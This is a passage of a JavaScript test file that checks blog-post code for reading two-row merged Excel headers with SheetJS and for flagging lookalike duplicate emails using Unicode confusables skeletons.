  const head = [["Name", "Q1", "", "Q2", ""], ["", "Revenue", "Cost", "Revenue", "Cost"], ["Ana", 1, 2, 3, 4]];
  const good = ["A1:A2", "B1:C1", "D1:E1"];
  assert.deepStrictEqual(readTwoRowTable(thSheet(head, good)).columns, ["Name", "Q1 Revenue", "Q1 Cost", "Q2 Revenue", "Q2 Cost"]);
  // Merged in the second header row.
  assert.deepStrictEqual(thError(thSheet(head, [...good, "B2:C2"])), ["B2:C2: merged in the second header row"]);
  // A merge from the header into the data.
  assert.deepStrictEqual(thError(thSheet(head, ["A1:A3", "B1:C1", "D1:E1"])), ["A1:A3: reaches below the header"]);
  // Three header rows: the second row has a merge of its own.
  const three = [["Name", "2026", "", "", ""], ["", "Q1", "", "Q2", ""], ["", "Revenue", "Cost", "Revenue", "Cost"], ["Ana", 1, 2, 3, 4]];
  assert.deepStrictEqual(thError(thSheet(three, ["A1:A3", "B1:E1", "B2:C2", "D2:E2"])),
    ["A1:A3: reaches below the header", "B2:C2: merged in the second header row", "D2:E2: merged in the second header row", "row 1: no group label covers two columns; is this a one-row header?", 'E2: "2026" is used twice']);
  // A one-row header: no merge across columns, so row 2 would be read as names.
  assert.deepStrictEqual(thError(thSheet([["Name", "Email"], ["Ana", "ana@example.com"], ["Bo", "bo@example.com"]])),
    ["row 1: no group label covers two columns; is this a one-row header?"]);
  // A column with data but no name.
  assert.deepStrictEqual(thError(thSheet([["Name", "Q1", "", ""], ["", "Revenue", "Cost", ""], ["Ana", 1, 2, "late"]], ["A1:A2", "B1:C1"])),
    ["D2: the column has data but no name"]);
  // A name used twice, ignoring case: a label merged across and down.
  assert.deepStrictEqual(thError(thSheet([["Name", "", "Q1", ""], ["", "", "Revenue", "Cost"], ["Ana", "x", 1, 2]], ["A1:B2", "C1:D1"])),
    ['B2: "Name" is used twice']);
  assert.deepStrictEqual(thError(thSheet([["Q1", "", "q1", ""], ["Cost", "Cost", "COST", "x"], [1, 2, 3, 4]], ["A1:B1", "C1:D1"])),
    ['B2: "Q1 Cost" is used twice', 'C2: "q1 COST" is used twice']);
  // A sub-label without a group, next to grouped columns.
  assert.deepStrictEqual(thError(thSheet([["Q1", "", ""], ["Revenue", "Cost", "Notes"], [1, 2, "x"]], ["A1:B1"])),
    ['C2: "Notes" has no group label above it']);
  // Group labels typed over every column, without merges, are accepted.
  assert.deepStrictEqual(readTwoRowTable(thSheet([["Name", "Q1", "Q1"], ["", "Revenue", "Cost"], ["Ana", 1, 2]], ["A1:A2"])).columns,
    ["Name", "Q1 Revenue", "Q1 Cost"]);
  // A title merged across the whole table, inside the stored range.
  assert.deepStrictEqual(thError(thSheet([["Sales report", "", ""], ["Name", "Q1", ""], ["", "Revenue", "Cost"], ["Ana", 1, 2]], ["A1:C1", "A2:A3", "B2:C2"])),
    ["A1:C1: spans the whole table; is it a title?", "A2:A3: merged in the second header row", "B2:C2: merged in the second header row",
     "row 1: no group label covers two columns; is this a one-row header?", 'B2: "Q1" has no group label above it', "C2: the column has data but no name"]);
  // The header-row post's workflow: move the stored range past a merged title.
  const report = thSheet([["Sales report", "", ""], ["Name", "Q1", ""], ["", "Revenue", "Cost"], ["Ana", 1, 2]], ["A1:C1", "A2:A3", "B2:C2"]);
  report["!ref"] = "A2:C4";
  assert.deepStrictEqual(readTwoRowTable(report).records, [{ Name: "Ana", "Q1 Revenue": 1, "Q1 Cost": 2 }]);
  // A merge that starts above the moved range and reaches into the header.
  const tall = thSheet([["Notes", "", ""], ["", "Q1", ""], ["", "Revenue", "Cost"], ["Ana", 1, 2]], ["A1:A3", "B2:C2"]);
  tall["!ref"] = "A2:C4";
  assert.deepStrictEqual(thError(tall), ["A1:A3: starts above the header", "A3: the column has data but no name"]);
  // A merge beside the table (outside the stored range) is ignored.
  const beside = thSheet([["Name", "Q1", ""], ["", "Revenue", "Cost"], ["Ana", 1, 2]], ["A1:A2", "B1:C1", "E1:F1"]);
  assert.deepStrictEqual(readTwoRowTable(beside).columns, ["Name", "Q1 Revenue", "Q1 Cost"]);
  // Dates in the data are not formatted: sheet_to_json returns the serial number.
  const dates = XLSX.utils.aoa_to_sheet([["Name", "Q1", ""], ["", "Due", "Cost"], ["Ana", 46023, 2]]);
  dates.B3.z = "yyyy-mm-dd";
  dates["!merges"] = ["A1:A2", "B1:C1"].map((a) => XLSX.utils.decode_range(a));
  const db = XLSX.utils.book_new(); XLSX.utils.book_append_sheet(db, dates, "S");
  const dback = XLSX.read(XLSX.write(db, { type: "buffer", bookType: "xlsx" }));
  assert.strictEqual(readTwoRowTable(dback.Sheets.S).records[0]["Q1 Due"], 46023);
  assert.strictEqual(dback.Sheets.S.B3.w, "2026-01-01");
  // A merge cut by a narrowed stored range.
  const cut = thSheet([["Name", "", "Q1", ""], ["", "", "Revenue", "Cost"], ["", "Ana", 1, 2]], ["A1:B2", "C1:D1"]);
  cut["!ref"] = "B1:D3";
  assert.deepStrictEqual(thError(cut), ["A1:B2: crosses the table's edge", 'B2: the column has data but no name']);
  // Limit named in the post: a one-row header with a repeated name passes the check.
  const fooled = readTwoRowTable(thSheet([["Name", "Notes", "Notes"], ["Ana", "late", "paid"], ["Bo", "", ""]]));
  assert.deepStrictEqual(fooled.columns, ["Name Ana", "Notes late", "Notes paid"]);
  // Records carry a hidden 0-based __rowNum__.
  const numbered = readTwoRowTable(sales).records;
  assert.deepStrictEqual(numbered.map((r) => r.__rowNum__), [2, 3, 4]);
  assert(!Object.keys(numbered[0]).includes("__rowNum__"));
  // A group spanning every column is read as a title.
  assert.deepStrictEqual(thError(thSheet([["Q1", ""], ["Revenue", "Cost"], [1, 2]], ["A1:B1"])),
    ["A1:B1: spans the whole table; is it a title?", "row 1: no group label covers two columns; is this a one-row header?", 'B2: "Cost" has no group label above it']);
  // An empty sheet.
  assert.deepStrictEqual(thError({}), ["the sheet is empty"]);
  assert.deepStrictEqual(thError(XLSX.utils.aoa_to_sheet([])), ["the sheet is empty"]);
});
ok("th: a CSV has no merges and is refused", () => {
  const book = XLSX.read("Region,Q1,\n,Revenue,Cost\nNorth,1,2\n", { type: "string" });
  const lines = thError(book.Sheets[book.SheetNames[0]]);
  assert.strictEqual(lines[0], "row 1: no group label covers two columns; is this a one-row header?");
});
ok("th: edge cases the post mentions", () => {
  // A column with neither name nor data is left out of the records.
  const gap = readTwoRowTable(thSheet([["Name", "", "Q1", ""], ["", "", "Revenue", "Cost"], ["Ana", "", 1, 2]], ["A1:A2", "C1:D1"]));
  assert.deepStrictEqual(gap.columns, ["Name", "Q1 Revenue", "Q1 Cost"]);
  assert.deepStrictEqual(gap.records, [{ Name: "Ana", "Q1 Revenue": 1, "Q1 Cost": 2 }]);
  // Line breaks and double spaces inside a header cell become one space.
  const wrapped = readTwoRowTable(thSheet([["Name", "Q1\n2026", ""], ["", "Revenue\n(EUR)", "Cost  (EUR)"], ["Ana", 1, 2]], ["A1:A2", "B1:C1"]));
  assert.deepStrictEqual(wrapped.columns, ["Name", "Q1 2026 Revenue (EUR)", "Q1 2026 Cost (EUR)"]);
  // A number as a group label.
  assert.deepStrictEqual(readTwoRowTable(thSheet([["Name", 2026, ""], ["", "Revenue", "Cost"], ["Ana", 1, 2]], ["A1:A2", "B1:C1"])).columns,
    ["Name", "2026 Revenue", "2026 Cost"]);
  // A date as a group label shows the text Excel displays, not the serial number.
  const dated = XLSX.utils.aoa_to_sheet([["Name", 46023, ""], ["", "Revenue", "Cost"], ["Ana", 1, 2]]);
  dated.B1.z = "mmm yyyy";
  dated["!merges"] = [XLSX.utils.decode_range("A1:A2"), XLSX.utils.decode_range("B1:C1")];
  const book = XLSX.utils.book_new(); XLSX.utils.book_append_sheet(book, dated, "S");
  const back = XLSX.read(XLSX.write(book, { type: "buffer", bookType: "xlsx" }));
  assert.deepStrictEqual(readTwoRowTable(back.Sheets.S).columns, ["Name", "Jan 2026 Revenue", "Jan 2026 Cost"]);
  // Blank data rows are skipped; merged data cells keep their value in the first row only.
  const rows = readTwoRowTable(thSheet([["Region", "Q1", ""], ["", "Revenue", "Cost"], ["North", 1, 2], [], ["", 3, 4]], ["A1:A2", "B1:C1", "A3:A5"])).records;
  assert.deepStrictEqual(rows, [{ Region: "North", "Q1 Revenue": 1, "Q1 Cost": 2 }, { Region: "", "Q1 Revenue": 3, "Q1 Cost": 4 }]);
  // A sheet whose stored range starts at C3 keeps Excel addresses.
  const moved = thSheet([["Name", "Q1", ""], ["", "Revenue", "Revenue"], ["Ana", 1, 2]], ["C3:C4", "D3:E3"], "C3");
  assert.strictEqual(moved["!ref"], "C3:E5");
  assert.deepStrictEqual(thError(moved), ['E4: "Q1 Revenue" is used twice']);
  const movedOk = thSheet([["Name", "Q1", ""], ["", "Revenue", "Cost"], ["Ana", 1, 2]], ["C3:C4", "D3:E3"], "C3");
  assert.deepStrictEqual(readTwoRowTable(movedOk).records, [{ Name: "Ana", "Q1 Revenue": 1, "Q1 Cost": 2 }]);
  // A title above the header: move the start of the stored range to the header, as the post says.
  const titled = thSheet([["Sales report 2026"], ["Region", "Q1", ""], ["", "Revenue", "Cost"], ["North", 1, ""]], ["A2:A3", "B2:C2"]);
  assert.deepStrictEqual(thError(titled), ["A2:A3: merged in the second header row", "B2:C2: merged in the second header row", "row 1: no group label covers two columns; is this a one-row header?", 'B2: "Q1" has no group label above it', "C2: the column has data but no name"]);
  const range = XLSX.utils.decode_range(titled["!ref"]); range.s.r = 1; titled["!ref"] = XLSX.utils.encode_range(range);
  assert.deepStrictEqual(readTwoRowTable(titled).records, [{ Region: "North", "Q1 Revenue": 1, "Q1 Cost": "" }]); // defval: ""
  // A header with no data rows gives no records.
  assert.deepStrictEqual(readTwoRowTable(thSheet([["Name", "Q1", ""], ["", "Revenue", "Cost"]], ["A1:A2", "B1:C1"])).records, []);
});
ok("th: snippets have no invisible characters", () => {
  for (const s of ["// Sales.xlsx: \"Q1\" is merged over C1:D1, \"Q2\" over E1:F1,\n// \"Region\" over A1:A2 and \"Rep\" over B1:B2.\nconst sheet = workbook.Sheets[workbook.SheetNames[0]];\nconst records = XLSX.utils.sheet_to_json(sheet, { defval: \"\" });\nObject.keys(records[0]).join(\", \"); // 'Region, Rep, Q1, __EMPTY, Q2, __EMPTY_1'\nrecords[0].Q1;                      // 'Revenue'  (header row 2, read as data)\nrecords.length;                     // 4  (three sales rows plus that one)\n", "// npm install https://cdn.sheetjs.com/xlsx-0.20.3/xlsx-0.20.3.tgz\nimport * as XLSX from \"xlsx\";\n\n// Reads a sheet whose header has two rows: group labels such as \"Q1\" in the\n// first row, over the columns they group, and names such as \"Revenue\" under\n// them. Returns { columns, records }, or throws an Error whose `problems`\n// list has one line per header cell to fix, starting with its Excel address.\nexport function readTwoRowTable(sheet) {\n  const fail = (problems) =>\n    Object.assign(new Error(problems.join(\"\\n\")), { problems });\n  if (!sheet?.[\"!ref\"]) throw fail([\"the sheet is empty\"]);\n  const { s, e } = XLSX.utils.decode_range(sheet[\"!ref\"]);\n  const text = (r, c) => {\n    const cell = sheet[XLSX.utils.encode_cell({ r, c })];\n    return String(cell?.w ?? cell?.v ?? \"\").replace(/\\s+/g, \" \").trim();\n  };\n  const top = [], below = [], problems = [];\n  for (let c = s.c; c <= e.c; c++) {\n    top[c] = text(s.r, c);\n    below[c] = text(s.r + 1, c);\n  }\n\n  // A merged cell stores its value in its first cell only: copy it across.\n  for (const m of sheet[\"!merges\"] ?? []) {\n    const outside = m.e.r < s.r || m.s.r > s.r + 1 || m.e.c < s.c || m.s.c > e.c;\n    if (outside) continue; // above the header, in the data, or beside the table\n    const where = XLSX.utils.encode_range(m);\n    if (m.s.r < s.r) problems.push(`${where}: starts above the header`);\n    else if (m.s.r > s.r) problems.push(`${where}: merged in the second header row`);\n    else if (m.e.r > s.r + 1) problems.push(`${where}: reaches below the header`);\n    else if (m.s.c < s.c || m.e.c > e.c) problems.push(`${where}: crosses the table's edge`);\n    else if (m.e.r === s.r && m.s.c <= s.c && m.e.c >= e.c) {\n      problems.push(`${where}: spans the whole table; is it a title?`);\n    } else {\n      for (let c = m.s.c; c <= m.e.c; c++) {\n        top[c] = top[m.s.c];\n        if (m.e.r === s.r + 1) below[c] = \"\"; // merged down, like \"Region\"\n      }\n    }\n  }\n\n  // At least one group label must cover two columns that have names under\n  // them. Without one, row 2 is probably data under a one-row header.\n  let hasGroup = false;\n  for (let c = s.c + 1; c <= e.c; c++) {\n    if (top[c] && top[c] === top[c - 1] && below[c] && below[c - 1]) hasGroup = true;\n  }\n  if (!hasGroup) {\n    problems.push(`row ${s.r + 1}: no group label covers two columns; ` +\n      \"is this a one-row header?\");\n  }\n\n  const columns = [];\n  for (let c = s.c; c <= e.c; c++) {\n    const at = XLSX.utils.encode_cell({ r: s.r + 1, c });\n    const name = [top[c], below[c]].filter(Boolean).join(\" \");\n    let hasData = false;\n    for (let r = s.r + 2; r <= e.r && !hasData; r++) hasData = text(r, c) !== \"\";\n    const lower = name.toLowerCase();\n    if (!name && hasData) {\n      problems.push(`${at}: the column has data but no name`);\n    } else if (name && !top[c]) {\n      problems.push(`${at}: \"${name}\" has no group label above it`);\n    } else if (name && columns.some((n) => n?.toLowerCase() === lower)) {\n      problems.push(`${at}: \"${name}\" is used twice`);\n    }\n    columns.push(name || null); // null: an empty column, left out of the records\n  }\n  if (problems.length) throw fail(problems);\n\n  const records = XLSX.utils.sheet_to_json(sheet, {\n    header: columns, range: s.r + 2, defval: \"\" });\n  return { columns: columns.filter(Boolean), records };\n}\n", "import * as XLSX from \"xlsx\";\nimport { readTwoRowTable } from \"./read-two-row-table.js\";\n\nconst workbook = XLSX.read(await file.arrayBuffer());\nconst sheet = workbook.Sheets[workbook.SheetNames[0]];\ntry {\n  const { columns, records } = readTwoRowTable(sheet);\n  // columns: Region, Rep, Q1 Revenue, Q1 Cost, Q2 Revenue, Q2 Cost\n  // records[1]: { Region: 'North', Rep: 'Bo', 'Q1 Revenue': 90, 'Q1 Cost': 50,\n  //                'Q2 Revenue': 80, 'Q2 Cost': 40 }\n  showPreview(columns, records);\n} catch (error) {\n  showProblems(error.problems ?? [String(error)]); // one line per cell to fix\n}\n", "// The same report with \"Q1\" and \"Q2\" centered over their columns, not merged.\n// Each label sits in C1 or E1 alone, so readTwoRowTable throws:\nrow 1: no group label covers two columns; is this a one-row header?\nD2: \"Cost\" has no group label above it\nF2: \"Cost\" has no group label above it\n"]) assert(!/[\u00a0\u00ad\u200b-\u200f\u2028\u2029\u202f\u2060\u3000\ufeff]/.test(s));
});
}

// --- blog/find-lookalike-duplicate-emails-javascript ---
{
// Reads Unicode's confusables.txt into a Map from a character to its
// prototype: the character or short sequence that stands for its lookalikes.
function parseConfusables(text) {
  const prototypes = new Map();
  const toChars = (hex) =>
    String.fromCodePoint(...hex.split(" ").map((code) => parseInt(code, 16)));
  text.split(/\r?\n/).forEach((line, i) => {
    const data = line.split("#")[0].trim();
    if (data === "") return; // a comment or a blank line
    const fields = data.split(";").map((field) => field.trim());
    const valid = fields.length === 3 &&
      /^[0-9A-F]{4,6}$/.test(fields[0]) &&
      /^[0-9A-F]{4,6}( [0-9A-F]{4,6})*$/.test(fields[1]);
    if (!valid) throw new Error(`confusables.txt line ${i + 1}: not an entry`);
    prototypes.set(toChars(fields[0]), toChars(fields[1]));
  });
  if (prototypes.size === 0) throw new Error("confusables.txt: no entries");
  return prototypes;
}

// Zero-width space, soft hyphen and other characters that show nothing.
const IGNORABLE = /\p{Default_Ignorable_Code_Point}/u;

// The UTS #39 skeleton of left-to-right text. Two values look alike when
// their skeletons are equal. Compare skeletons; never show or store them
// in place of the value.
function skeleton(text, prototypes) {
  let result = "";
  for (const char of text.normalize("NFD")) {
    if (IGNORABLE.test(char)) continue;
    result += prototypes.get(char) ?? char;
  }
  return result.normalize("NFD");
}

// One cleaning rule for every email you compare: imported, stored or keyed.
// NFC makes "e" + a separate accent mark equal to the single character.
// Lowercasing the whole address is a product choice (see below).
// Accepts null and numbers, because cells can be empty or numeric.
function cleanEmail(value) {
  if (value == null) return "";
  return String(value).normalize("NFC").trim().toLowerCase();
}

// The key two emails must share to look alike. The skeleton is lowercased
// too, because confusables.txt maps the digit 0 to a capital O.
function emailKey(value, prototypes) {
  return skeleton(cleanEmail(value), prototypes).toLowerCase();
}

// Finds imported emails that look like a stored email or another row,
// but are not equal to it. Exact duplicates are left to your normal check.
function findLookalikeEmails(column, prototypes, stored = []) {
  const storedSet = new Set(stored.map(cleanEmail).filter(Boolean));
  const emails = column.map(cleanEmail);
  const keys = emails.map((email) => emailKey(email, prototypes));

  // Group every different spelling by its skeleton.
  const groups = new Map(); // skeleton -> Set of spellings
  const add = (key, email) => {
    if (!groups.has(key)) groups.set(key, new Set());
    groups.get(key).add(email);
  };
  for (const email of storedSet) add(emailKey(email, prototypes), email);
  emails.forEach((email, i) => add(keys[i], email));

  const problems = [];
  emails.forEach((email, index) => {
    if (email === "" || storedSet.has(email)) return; // empty, or stored exactly
    const key = keys[index];
    // An empty key means only invisible characters: the cell looks empty but is not.
    const looksLike = key === "" ? [] : [...groups.get(key)].filter((other) => other !== email);
    if (key !== "" && looksLike.length === 0) return;
    const knownMatches = looksLike.filter((other) => storedSet.has(other));
    problems.push({ index, email, looksLike, knownMatches, oddChars: oddChars(email, looksLike) });
  });
  return problems;
}

// Characters outside printable ASCII that the email has more of than every
// spelling it looks like: usually the ones the user has to retype.
function oddChars(email, looksLike) {
  const count = (text, char) => text.split(char).length - 1;
  const unusual = [...new Set(email.match(/[^\x20-\x7e]/gu) ?? [])];
  return unusual.filter((char) =>
    looksLike.every((other) => count(other, char) < count(email, char)));
}

const lePath = require("path").join(__dirname, "fixtures", "confusables-18.0.0.txt");
const leText = require("fs").readFileSync(lePath, "utf8");
const prototypes = parseConfusables(leText);
const same = (a, b) => skeleton(a, prototypes) === skeleton(b, prototypes);
const find = (column, stored) => findLookalikeEmails(column, prototypes, stored);

ok("le: the data file is the version, size and entry count the post names", () => {
  assert(/^# Date: 2026-08-06/m.test(leText) && /^# Version: 18\.0\.0$/m.test(leText));
  assert(leText.includes("https://www.unicode.org/terms_of_use.html"));
  assert.strictEqual(prototypes.size, 6712);
  const bytes = require("fs").statSync(lePath).size;
  assert.strictEqual(Math.round(bytes / 1000), 763);
  for (const level of [6, 9]) { const gz = require("zlib").gzipSync(require("fs").readFileSync(lePath), { level }).length; assert(gz > 130000 && gz < 140000, gz); }
  for (const source of prototypes.keys()) assert.strictEqual([...source].length, 1);
});
ok("le: the two lines quoted in the post", () => {
  assert(/^0430 ;\t0061 ;\tMA\t/m.test(leText) && /^006D ;\t0072 006E ;\tMA\t/m.test(leText));
  assert.strictEqual(prototypes.get("\u0430"), "a");
  assert.strictEqual(prototypes.get("m"), "rn");
});
ok("le: parseConfusables rejects what is not the file", () => {
  const bad = (text, pattern) => assert.throws(() => parseConfusables(text), pattern);
  bad("<!DOCTYPE html>\n<html>", /line 1: not/);
  bad("# confusables.txt\n\n0430 ; 0061\n", /line 3: not/);
  bad("0430 ; 0061 ; MA\nhello ; 0061 ; MA\n", /line 2: not/);
  bad("0430 ; 61 ; MA\n", /line 1: not/);
  bad("", /no entries/);
  bad("# only comments\n\n", /no entries/);
  const small = parseConfusables("0430 ;\t0061 ;\tMA\t# ( \u0430 \u2192 a )\r\n006D ; 0072 006E ; MA\r\n");
  assert.deepStrictEqual([...small], [["\u0430", "a"], ["m", "rn"]]);
});
ok("le: plain-ASCII mappings are the ones the post lists", () => {
  const ascii = [];
  for (let c = 32; c < 127; c++) { const ch = String.fromCharCode(c); if (prototypes.has(ch)) ascii.push(ch + ">" + prototypes.get(ch)); }
  assert.deepStrictEqual(ascii, ['"' + ">''", "%>\u00b0/\u2080", "0>O", "1>l", "I>l", "`>'", "m>rn", "|>l"]);
  assert(!same("vv", "w") && !same("cl", "d"));
  assert.strictEqual(emailKey("b0b@example.com", prototypes), emailKey("Bob@example.com", prototypes));
  assert.notStrictEqual(skeleton("b0b@example.com", prototypes), skeleton("bob@example.com", prototypes)); // why the key lowercases
  assert.strictEqual(emailKey("b|l@x.io", prototypes), emailKey("bll@x.io", prototypes));
  assert.deepStrictEqual(find(["b0b@example.com"], ["bob@example.com"])[0].knownMatches, ["bob@example.com"]);
  assert(same("Ian", "lan") && !same("ian", "lan"));
  assert.deepStrictEqual(find(["Ian@example.com"], ["lan@example.com"]), []);
  // Two rows inside the file, one with a Cyrillic letter: only that row has oddChars.
  assert.deepStrictEqual(find(["bo@example.com", "bo@ex\u0430mple.com"]).map((p) => p.oddChars.length), [0, 1]);
  // Turkish dotted capital I lowercases to i + a combining dot: not matched, like an accent.
  assert.strictEqual("\u0130nfo".toLowerCase(), "i\u0307nfo");
  assert.deepStrictEqual(find(["\u0130nfo@x.io"], ["info@x.io"]), []);
  // The stored email can be the odd one: check it before offering it.
  const [p] = find(["bo@example.com"], ["bo@exa\u200bmple.com"]);
  assert.deepStrictEqual(p.oddChars, []);
  assert.deepStrictEqual(oddChars(p.knownMatches[0], [p.email]), ["\u200b"]);
});
ok("le: the problem lines give what the comment says", () => {
  const src = "const stored = [\"bo@example.com\", \"bob@example.com\"];\nconst imported = [\"bo@ex\\u0430mple.com\", \"b0b@example.com\"];\n\nimported.filter((email) => stored.includes(email)); // [] - no duplicates found\n";
  assert.deepStrictEqual(new Function(src.replace(/\nimported\.filter/, "\nreturn imported.filter"))(), []);
  assert(src.includes("// [] - no duplicates found"));
  assert.strictEqual("bo@ex\u0430mple.com".normalize("NFKC").toLowerCase(), "bo@ex\u0430mple.com");
  assert.notStrictEqual("rnia".normalize("NFKC"), "mia");
});
ok("le: the skeleton table in the post matches the data", () => {
  for (const [a, b, [shownA, shownB, , answer]] of [["bo@example.com", "bo@ex\u0430mple.com", ["bo@example.com", "bo@ex\u0430mple.com", "Cyrillic \u0430 (U+0430)", "yes"]], ["mia@example.com", "rnia@example.com", ["mia@example.com", "rnia@example.com", "m and rn", "yes"]], ["bob1@example.com", "bobl@example.com", ["bob1@example.com", "bobl@example.com", "digit 1 and letter l", "yes"]], ["bo@example.com", "bo@exa\u200bmple.com", ["bo@example.com", "bo@exa\\u200bmple.com", "zero-width space, written here as an escape", "yes"]], ["bo@example.com", "\uff42\uff4f@example.com", ["bo@example.com", "\uff42\uff4f@example.com", "full-width letters", "yes"]], ["jose@example.com", "jos\u00e9@example.com", ["jose@example.com", "jos\u00e9@example.com", "an accent", "no"]], ["bo@example.com", "bo@exmaple.com", ["bo@example.com", "bo@exmaple.com", "a typo", "no"]]]) {
    const show = (v) => v.replace(/\u200b/g, "\\u200b");
    assert.strictEqual(shownA, show(a)); assert.strictEqual(shownB, show(b));
    assert.strictEqual(same(a, b) ? "yes" : "no", answer, a + " / " + b);
    assert.notStrictEqual(a, b);
  }
  assert.strictEqual(skeleton("anna@example.com", prototypes), "anna@exarnple.corn");
  assert(!same("RNIA", "MIA") && same("rnia", "mia")); // why lowercase
});
ok("le: cleanEmail", () => {
  assert.strictEqual(cleanEmail(null), ""); assert.strictEqual(cleanEmail(undefined), "");
  assert.strictEqual(cleanEmail(42), "42");
  assert.strictEqual(cleanEmail("  Jose\u0301@X.io "), "jos\u00e9@x.io");
  assert.strictEqual(cleanEmail("\ufeff\u00a0"), "");
});
ok("le: the example prints what its comments say", () => {
  const src = "// Shows a character as its code point, so the user can see what to retype.\nconst codePoint = (char) =>\n  \"U+\" + char.codePointAt(0).toString(16).toUpperCase().padStart(4, \"0\");\n\nconst stored = [\"bo@example.com\", \"Bob@example.com\", \"m\\u00fcller@example.de\"];\nconst column = [\"bo@ex\\u0430mple.com\", \"B0B@example.com\", \"rn\\u00fcller@example.de\", \"kim@example.com\"];\n\nfor (const problem of findLookalikeEmails(column, prototypes, stored)) {\n  const row = problem.index + 2; // header in row 1, no rows skipped\n  const odd = problem.oddChars.map(codePoint).join(\" \") || \"none\";\n  console.log(`Row ${row}: looks like ${problem.looksLike.join(\", \")}; odd: ${odd}`);\n}\n// Row 2: looks like bo@example.com; odd: U+0430\n// Row 3: looks like bob@example.com; odd: none\n// Row 4: looks like m\u00fcller@example.de; odd: none\n";
  const logs = [];
  new Function("prototypes", "findLookalikeEmails", "console", src)(prototypes, findLookalikeEmails, { log: (line) => logs.push(line) });
  const expected = src.split("\n").filter((l) => /^\/\/ Row /.test(l)).map((l) => l.slice(3));
  assert.strictEqual(expected.length, 3);
  assert.deepStrictEqual(logs, expected);
});
ok("le: fields, order, empty cells, numbers and the decision-table examples", () => {
  // Cyrillic a: one known match, odd character listed; value trimmed and cleaned.
  assert.deepStrictEqual(find([" Bo@Ex\u0430mple.com "], ["BO@example.com ", null, undefined, ""]),
    [{ index: 0, email: "bo@ex\u0430mple.com", looksLike: ["bo@example.com"], knownMatches: ["bo@example.com"], oddChars: ["\u0430"] }]);
  // rn for m: one known match, no odd characters.
  assert.deepStrictEqual(find(["rnia@example.com"], ["mia@example.com"])[0].oddChars, []);
  // Several known matches: stored first, no single suggestion.
  assert.deepStrictEqual(find(["b\u043ebl@example.com"], ["bob1@example.com", "bobl@example.com"])[0].knownMatches,
    ["bob1@example.com", "bobl@example.com"]);
  // Several known matches without odd characters.
  const several = find(["mia1@example.com"], ["mial@example.com", "rnial@example.com"])[0];
  assert.deepStrictEqual([several.knownMatches, several.oddChars], [["mial@example.com", "rnial@example.com"], []]);
  // Two rows of the file look alike: both reported, each pointing at the other.
  assert.deepStrictEqual(find(["mia@example.com", "rnia@example.com"]).map((p) => [p.index, p.looksLike, p.knownMatches]),
    [[0, ["rnia@example.com"], []], [1, ["mia@example.com"], []]]);
  // Stored first, then the file's spellings in file order, each once.
  assert.deepStrictEqual(find(["rnia@example.com", "mi\u0430@example.com", "rnia@example.com"], ["mia@example.com"])[0].looksLike,
    ["mia@example.com", "mi\u0430@example.com"]);
  assert.strictEqual(find(Array(300).fill("rnia@x.io").concat(["mia@x.io"]))[0].looksLike.length, 1);
  // Exact stored emails and exact repeats are not reported, also with case differences.
  assert.deepStrictEqual(find(["a@x.io", "A@X.io", "", null, undefined], ["a@x.io"]), []);
  assert.deepStrictEqual(find(["mia@x.io", "rnia@x.io"], ["mia@x.io", "RNIA@x.io"]), []);
  // index keeps its place past empty cells.
  assert.strictEqual(find(["", null, "bo@ex\u0430mple.com"], ["bo@example.com"])[0].index, 2);
  // Numbers are compared as text.
  assert.deepStrictEqual(find([10, "l0"], [10]).map((p) => p.email), ["l0"]);
  // Accents: different emails, not reported. Decomposed accents equal composed ones.
  assert.deepStrictEqual(find(["jos\u00e9@x.io"], ["jose@x.io"]), []);
  assert.deepStrictEqual(find(["jose\u0301@x.io"], ["jos\u00e9@x.io"]), []);
  // Without stored emails nothing gets a suggestion.
  assert(find(["mia@x.io", "rnia@x.io"]).every((p) => p.knownMatches.length === 0));
});
ok("le: oddChars counts, invisible-only cells, trim", () => {
  assert.deepStrictEqual(find(["bo@exa\u200bmple.com"], ["bo@example.com"])[0].oddChars, ["\u200b"]);
  assert.deepStrictEqual(find(["rn\u00fcller@x.de"], ["m\u00fcller@x.de"])[0].oddChars, []);
  // Stored already has one Cyrillic a; the import has two: still listed.
  assert.deepStrictEqual(find(["\u0430nn\u0430@x.io"], ["\u0430nna@x.io"])[0].oddChars, ["\u0430"]);
  assert.deepStrictEqual(find(["\u0430nna@x.io"], ["\u0430nna@x.io", "anna@x.io"]), []);
  assert.deepStrictEqual(oddChars("\u0430nna", ["\u0430nna", "anna"]), []);
  // A cell of only invisible characters: reported, no candidates.
  assert.deepStrictEqual(find(["\u200b", "a@x.io"], ["a@x.io", "\u200d"]),
    [{ index: 0, email: "\u200b", looksLike: [], knownMatches: [], oddChars: ["\u200b"] }]);
  // Spaces, no-break spaces and BOM are trimmed away: empty, skipped.
  assert.deepStrictEqual(find(["\ufeff", "\u00a0 ", "  "]), []);
});
ok("le: limits the post states", () => {
  assert(same("arnie@example.com", "amie@example.com"));
  assert(!same("bo@example.com", "bo@exmaple.com"));
  assert.deepStrictEqual(find(["bo+news@example.com", "b.o@example.com"], ["bo@example.com"]), []);
  const puny = require("url").domainToASCII("ex\u0430mple.com");
  assert(puny.startsWith("xn--"));
  assert.strictEqual(require("url").domainToUnicode(puny), "ex\u0430mple.com");
  assert.deepStrictEqual(find(["bo@" + puny], ["bo@example.com"]), []);
  assert.strictEqual(find(["bo@" + require("url").domainToUnicode(puny)], ["bo@example.com"]).length, 1);
  assert(same("sku-io", "sku-io") && !same("sku-io", "sku-10") && same("SKU-IO", "SKU-10"));
});
ok("le: the stored-key snippet gives the same result as passing every stored email", () => {
  const column = ["bo@ex\u0430mple.com", "RNIA@example.com", " Kim@Example.com", "arnie@example.com", null];
  const got = new Function("emailKey", "prototypes", "column", "// Save emailKey(email, prototypes) in an indexed column next to each\n// stored email, computed by the same code as the import.\n\n// On import: the keys of the column, without repeats or empty cells.\nconst importKeys = [...new Set(column.map((email) => emailKey(email, prototypes)))]\n  .filter((key) => key !== \"\");\n\n// Ask your database for the stored emails whose key is in importKeys\n// (for example WHERE email_key = ANY($1)), then pass them as stored:\n// findLookalikeEmails(column, prototypes, storedMatches);\n" + "\nreturn { emailKey: (e) => emailKey(e, prototypes), importKeys };")(emailKey, prototypes, column);
  const stored = ["bo@example.com", "Mia@example.com", "kim@example.com", "amie@example.com", "zed@example.com"];
  const rows = stored.map((email) => ({ email, key: got.emailKey(email) }));
  assert(!got.importKeys.includes(""));
  const storedMatches = rows.filter((row) => got.importKeys.includes(row.key)).map((row) => row.email);
  assert.deepStrictEqual(storedMatches, ["bo@example.com", "Mia@example.com", "kim@example.com", "amie@example.com"]);
  assert.deepStrictEqual(find(column, storedMatches), find(column, stored));
  assert.strictEqual(find(column, storedMatches).length, 3);
  // A key built from the raw value would miss Mia.
